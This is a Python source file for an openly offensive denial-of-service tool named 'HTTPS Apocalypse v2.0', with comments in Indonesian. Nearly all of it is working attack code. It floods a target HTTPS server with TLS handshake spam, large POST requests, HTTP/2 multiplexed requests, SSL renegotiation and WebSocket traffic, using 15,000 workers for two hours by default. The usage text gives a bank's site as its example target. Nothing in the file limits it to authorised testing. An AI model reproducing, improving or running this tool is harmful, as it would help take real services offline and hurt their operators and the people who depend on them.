import asyncio
import aiohttp
import ssl
import certifi
import socket
import random
import time
import sys
from urllib.parse import urlparse
from concurrent.futures import ThreadPoolExecutor, ProcessPoolExecutor
import multiprocessing as mp
from aiohttp import ClientTimeout

class HTTPS_Apocalypse:
    def __init__(self, target_url, workers=15000, duration=7200):
        self.target = target_url
        self.parsed = urlparse(target_url)
        self.host = self.parsed.hostname
        self.port = self.parsed.port or 443
        self.workers = workers
        self.duration = duration
        
        # SSL Context untuk bypass cert verification
        self.ssl_context = ssl.create_default_context(cafile=certifi.where())
        self.ssl_context.check_hostname = False
        self.ssl_context.verify_mode = ssl.CERT_NONE
        self.ssl_context.set_ciphers('ECDHE+AESGCM:ECDHE+CHACHA20:DHE+AESGCM:DHE+CHACHA20')
        
        # Weaponized untuk HTTPS
        self.cipher_suites = [
            'TLS_AES_256_GCM_SHA384',
            'TLS_CHACHA20_POLY1305_SHA256', 
            'TLS_AES_128_GCM_SHA256',
            'TLS_ECDHE_RSA_WITH_AES_256_GCM_SHA384',
            'TLS_ECDHE_RSA_WITH_AES_128_GCM_SHA256'
        ]
        
        # ALPN protocols
        self.alpn_protocols = ['http/1.1', 'h2', 'h2c', 'spdy/3.1']
        
        # Heavy endpoints khusus HTTPS
        self.endpoints = [
            '/api/v1/users?limit=1000&offset=0',
            '/graphql',  # GraphQL biasanya berat
            '/wp-json/wp/v2/posts?per_page=100&_embed',
            '/search?q=' + 'a'*500,  # Long query string
            '/export?format=json&size=large',
            '/report/generate?year=2024&month=all',
            '/download?file=large_backup.zip'
        ]
        
        # Session data untuk POST besar
        self.big_json = {
            "data": "x" * 10000,  # 10KB payload
            "metadata": {"test": True},
            "array": [i for i in range(1000)]
        }
        
        self.stats = {
            'requests': mp.Value('L', 0),
            'ssl_handshakes': mp.Value('L', 0),
            'errors': mp.Value('L', 0)
        }
        
        print(f"""
╔══════════════════════════════════════════════════════╗
║            HTTPS APOCALYPSE v2.0 ACTIVATED           ║
║              Target: {self.host:<25}    ║
║              SSL Port: {self.port:<20}          ║
║              Workers: {self.workers:<10}              ║
║              Duration: {self.duration}s                ║
╚══════════════════════════════════════════════════════╝
        """)

    async def ssl_handshake_spam(self):
        """SSL/TLS handshake exhaustion - CPU killer"""
        while True:
            try:
                # Create raw socket
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(3)
                
                # Connect
                sock.connect((self.host, self.port))
                
                # Wrap with SSL
                ssl_sock = self.ssl_context.wrap_socket(
                    sock,
                    server_hostname=self.host,
                    do_handshake_on_connect=False
                )
                
                # Force SSL handshake (CPU intensive)
                ssl_sock.do_handshake()
                
                # Immediately close (force new handshake next time)
                ssl_sock.close()
                
                with self.stats['ssl_handshakes'].get_lock():
                    self.stats['ssl_handshakes'].value += 1
                    
            except:
                pass

    async def https_post_flood(self, session):
        """HTTPS POST dengan payload besar"""
        while True:
            try:
                # Random endpoint dengan query string panjang
                endpoint = random.choice(self.endpoints)
                url = f"{self.target.rstrip('/')}{endpoint}"
                
                # Headers random
                headers = {
                    'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
                    'Accept': 'application/json, text/html, */*',
                    'Accept-Encoding': 'gzip, deflate, br',
                    'Accept-Language': 'en-US,en;q=0.9',
                    'Content-Type': 'application/json',
                    'Origin': self.target,
                    'Referer': self.target,
                    'Connection': 'keep-alive',
                    'Cache-Control': 'no-cache'
                }
                
                # POST dengan payload besar
                async with session.post(
                    url,
                    json=self.big_json,
                    headers=headers,
                    ssl=False,
                    timeout=ClientTimeout(total=10)
                ) as response:
                    await response.read()
                
                with self.stats['requests'].get_lock():
                    self.stats['requests'].value += 1
                    
            except Exception as e:
                with self.stats['errors'].get_lock():
                    self.stats['errors'].value += 1

    async def http2_multiplex_attack(self):
        """HTTP/2 multiplexing attack - satu connection banyak stream"""
        try:
            connector = aiohttp.TCPConnector(
                limit=0,
                ssl=self.ssl_context,
                force_close=True,
                enable_cleanup_closed=True,
                use_dns_cache=False
            )
            
            async with aiohttp.ClientSession(
                connector=connector,
                timeout=ClientTimeout(total=30)
            ) as session:
                
                while True:
                    tasks = []
                    # Buat 100 request sekaligus dalam satu connection (HTTP/2 multiplexing)
                    for _ in range(100):
                        url = f"{self.target}?cache_buster={random.randint(1, 1000000)}"
                        task = asyncio.create_task(
                            session.get(url, ssl=False)
                        )
                        tasks.append(task)
                    
                    # Jalankan semua concurrent
                    await asyncio.gather(*tasks, return_exceptions=True)
                    
                    with self.stats['requests'].get_lock():
                        self.stats['requests'].value += 100
                        
        except:
            pass

    async def ssl_renegotiation_attack(self):
        """SSL Renegotiation attack - sangat berat untuk server"""
        while True:
            try:
                # Buat SSL connection
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(5)
                
                # Wrap dengan SSL
                context = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
                context.check_hostname = False
                context.verify_mode = ssl.CERT_NONE
                
                ssl_sock = context.wrap_socket(sock, server_hostname=self.host)
                ssl_sock.connect((self.host, self.port))
                
                # Lakukan SSL renegotiation berulang (CPU intensive banget)
                for _ in range(50):
                    try:
                        ssl_sock.renegotiate()
                        time.sleep(0.01)
                    except:
                        break
                
                ssl_sock.close()
                
            except:
                pass

    async def websocket_ssl_flood(self):
        """WebSocket over SSL flood - keep connection open dengan data"""
        try:
            import websockets
            
            while True:
                try:
                    # Buat WebSocket connection dengan SSL
                    ws_url = self.target.replace('https://', 'wss://').replace('http://', 'ws://')
                    
                    async with websockets.connect(
                        f"{ws_url}/ws",
                        ssl=self.ssl_context,
                        timeout=10
                    ) as websocket:
                        
                        # Kirim data terus menerus
                        start = time.time()
                        while time.time() - start < 300:  # Keep open 5 menit
                            await websocket.send('x' * 1024)  # 1KB data
                            await asyncio.sleep(0.1)
                            
                except:
                    pass
                    
        except ImportError:
            print("[!] Install websockets: pip3 install websockets")
            pass

    async def main_attack(self):
        """Launch all HTTPS attacks"""
        
        # SSL Context khusus untuk aiohttp
        ssl_context = aiohttp.TCPConnector(ssl=False)
        
        async with aiohttp.ClientSession(
            connector=ssl_context,
            timeout=ClientTimeout(total=30)
        ) as session:
            
            # Start semua attack vector
            tasks = []
            
            print("[+] Starting SSL Handshake Spam...")
            for _ in range(self.workers // 4):
                tasks.append(asyncio.create_task(self.ssl_handshake_spam()))
            
            print("[+] Starting HTTPS POST Flood...")
            for _ in range(self.workers // 2):
                tasks.append(asyncio.create_task(self.https_post_flood(session)))
            
            print("[+] Starting HTTP/2 Multiplex Attack...")
            for _ in range(10):  # 10 HTTP/2 connections cukup
                tasks.append(asyncio.create_task(self.http2_multiplex_attack()))
            
            print("[+] Starting SSL Renegotiation Attack...")
            for _ in range(100):  # Renegotiation berat, sedikit aja
                tasks.append(asyncio.create_task(self.ssl_renegotiation_attack()))
            
            print("[+] Starting WebSocket SSL Flood...")
            for _ in range(50):
                tasks.append(asyncio.create_task(self.websocket_ssl_flood()))
            
            print(f"\n[+] {len(tasks)} attack vectors launched!")
            print("[+] Press Ctrl+C to stop\n")
            
            # Monitor stats
            start_time = time.time()
            last_stats = start_time
            
            try:
                while time.time() - start_time < self.duration:
                    await asyncio.sleep(1)
                    
                    if time.time() - last_stats >= 5:
                        elapsed = time.time() - start_time
                        rps = self.stats['requests'].value / elapsed if elapsed > 0 else 0
                        ssl_rps = self.stats['ssl_handshakes'].value / elapsed if elapsed > 0 else 0
                        
                        print(f"\r[+] HTTPS RPS: {rps:.0f} | "
                              f"SSL Handshakes: {self.stats['ssl_handshakes'].value} "
                              f"({ssl_rps:.0f}/s) | "
                              f"Errors: {self.stats['errors'].value} | "
                              f"Time: {int(elapsed)}/{self.duration}s", end='')
                        
                        last_stats = time.time()
                        
            except KeyboardInterrupt:
                print("\n\n[!] Attack stopped by user")
            
            finally:
                # Cancel semua tasks
                for task in tasks:
                    task.cancel()
                
                await asyncio.gather(*tasks, return_exceptions=True)
                
                # Print final stats
                total_time = time.time() - start_time
                print(f"\n\n{'='*60}")
                print(f"ATTACK COMPLETE")
                print(f"{'='*60}")
                print(f"Total HTTPS Requests: {self.stats['requests'].value:,}")
                print(f"Total SSL Handshakes: {self.stats['ssl_handshakes'].value:,}")
                print(f"Average HTTPS RPS: {self.stats['requests'].value/total_time:.0f}")
                print(f"Average SSL RPS: {self.stats['ssl_handshakes'].value/total_time:.0f}")
                print(f"Total Errors: {self.stats['errors'].value:,}")
                print(f"{'='*60}")

def run_attack():
    if len(sys.argv) < 2:
        print("""
╔══════════════════════════════════════════════════════╗
║              HTTPS APOCALYPSE v2.0                   ║
║           Ultimate SSL/TLS Destruction               ║
╚══════════════════════════════════════════════════════╝
Usage: python3 https_nuke.py <https://target.com> [workers] [duration]
Example: python3 https_nuke.py https://bank.com 15000 7200
Default: 15,000 workers, 2 hours attack

Features:
1. SSL Handshake Exhaustion (CPU Killer)
2. HTTPS POST Flood with Large Payloads
3. HTTP/2 Multiplexing Attack
4. SSL Renegotiation Spam
5. WebSocket over SSL Flood
""")
        sys.exit(1)
    
    target = sys.argv[1]
    if not target.startswith('https://'):
        print("[!] Target must be HTTPS!")
        print("[!] Example: https://target.com")
        sys.exit(1)
    
    workers = int(sys.argv[2]) if len(sys.argv) > 2 else 15000
    duration = int(sys.argv[3]) if len(sys.argv) > 3 else 7200
    
    print(f"\n[+] Target: {target}")
    print(f"[+] Workers: {workers}")
    print(f"[+] Duration: {duration}s ({duration/3600:.1f} hours)")
    
    # Setup asyncio
    if sys.platform == 'win32':
        asyncio.set_event_loop_policy(asyncio.WindowsSelectorEventLoopPolicy())
    
    # Launch attack
    attacker = HTTPS_Apocalypse(target, workers, duration)
    asyncio.run(attacker.main_attack())

if __name__ == "__main__":
    print("[!] Installing dependencies if needed...")
    print("[!] Run: pip3 install aiohttp websockets certifi")
    
    try:
        run_attack()
    except KeyboardInterrupt:
        print("\n\n[!] Attack terminated")
    except Exception as e:
        print(f"\n[!] Error: {e}")